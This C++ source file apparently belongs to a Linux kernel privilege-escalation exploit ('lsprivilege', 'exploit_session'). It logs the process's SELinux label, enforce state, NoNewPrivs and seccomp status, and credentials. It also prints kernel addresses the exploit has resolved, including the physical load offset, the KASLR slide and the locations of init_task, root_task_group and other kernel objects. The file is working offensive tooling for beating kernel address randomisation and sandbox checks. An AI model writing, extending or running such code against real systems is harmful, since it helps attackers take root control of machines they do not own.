#include "attack/startup_diagnostics.hpp"

#include "kernel/target.h"
#include "profile/accessors.hpp"
#include "session/exploit_session.hpp"
#include "support/logging.h"
#include "support/native_resource.hpp"

#include <array>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <fcntl.h>
#include <string_view>
#include <unistd.h>

namespace lsprivilege::attack {
    void read_first_line(const char *path, char *buf, std::size_t len) {
        if (!len) {
            return;
        }
        snprintf(buf, len, "unreadable");
        support::UniqueFd fd(open(path, O_RDONLY | O_CLOEXEC));
        if (!fd.valid()) {
            return;
        }
        const ssize_t n = read(fd.get(), buf, len - 1);
        const int32_t saved_errno = errno;
        fd.reset();
        if (n <= 0) {
            errno = saved_errno;
            snprintf(buf, len, "unreadable");
            return;
        }
        buf[n] = 0;
        buf[strcspn(buf, "\r\n")] = 0;
    }

    void log_startup_context(void) {
        std::array<char, 256> attr{};
        std::array<char, 32> enforce{};
        std::array<char, 4096> status{};
        std::array<char, 160> limits{};
        snprintf(limits.data(), limits.size(),
                 "NoNewPrivs=? Seccomp=? Seccomp_filters=?");
        read_first_line("/proc/self/attr/current", attr.data(), attr.size());
        read_first_line("/sys/fs/selinux/enforce", enforce.data(), enforce.size());
        support::UniqueFd fd(open("/proc/self/status", O_RDONLY | O_CLOEXEC));
        if (fd.valid()) {
            const ssize_t n = read(fd.get(), status.data(), status.size() - 1);
            if (n > 0) {
                status[static_cast<size_t>(n)] = 0;
                const std::array<const char *, 3> names = {
                    "NoNewPrivs:", "Seccomp:", "Seccomp_filters:"
                };
                std::array<std::array<char, 32>, 3> values = {
                    {
                        std::array<char, 32>{"?"},
                        std::array<char, 32>{"?"},
                        std::array<char, 32>{"?"},
                    }
                };
                const std::string_view status_view(status.data(), static_cast<size_t>(n));
                for (size_t i = 0; i < names.size(); i++) {
                    const size_t at = status_view.find(names[i]);
                    if (at == std::string_view::npos) continue;
                    std::string_view rest =
                            status_view.substr(at + strlen(names[i]));
                    const size_t first = rest.find_first_not_of("\t ");
                    if (first == std::string_view::npos) {
                        values[i][0] = 0;
                        continue;
                    }
                    rest.remove_prefix(first);
                    size_t len = rest.find_first_of("\r\n");
                    if (len == std::string_view::npos) len = rest.size();
                    if (len >= values[i].size()) {
                        len = values[i].size() - 1;
                    }
                    memcpy(values[i].data(), rest.data(), len);
                    values[i][len] = 0;
                }
                snprintf(limits.data(), limits.size(), "NoNewPrivs=%s Seccomp=%s "
                         "Seccomp_filters=%s", values[0].data(), values[1].data(),
                         values[2].data());
            }
        }
        struct timespec boot;
        SYSCHK(clock_gettime(CLOCK_BOOTTIME, &boot));
        double boot_ms =
                static_cast<double>(boot.tv_sec) * 1000.0 + static_cast<double>(boot.tv_nsec) / 1e6;
        pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u "
                   "boot_ms=%.0f attr=%s enforce=%s\n",
                   getpid(), getuid(), geteuid(), getgid(), getegid(), boot_ms,
                   attr.data(), enforce.data());
        pr_success("startup limits pid=%d %s\n", getpid(), limits.data());
        pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
                   getpid(), kernel::BUILD_VARIANT_LABEL);
        pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
                   "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
                   "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
                   getpid(), (unsigned long long) session::g_exploit_session.addresses.phys_offset,
                   (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                   (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                         session::g_exploit_session.addresses.phys_offset),
                   (unsigned long long) lsprivilege::profile::slide_nfulnl_logger(),
                   (unsigned long long) lsprivilege::profile::slide_random_boot_id_data(),
                   (unsigned long long) lsprivilege::profile::slide_init_task(),
                   (unsigned long long) lsprivilege::profile::slide_root_task_group(),
                   (unsigned long long) lsprivilege::profile::slide_sysctl_bootid());
    }

    void init_p0_profile(void) {
        pr_info("p0 kernel_phys_load=%016llx delta=%016llx\n",
                (unsigned long long) session::g_exploit_session.addresses.phys_load(),
                (unsigned long long) (session::g_exploit_session.addresses.phys_load() -
                                      session::g_exploit_session.addresses.phys_offset));
    }
} // namespace lsprivilege::attack
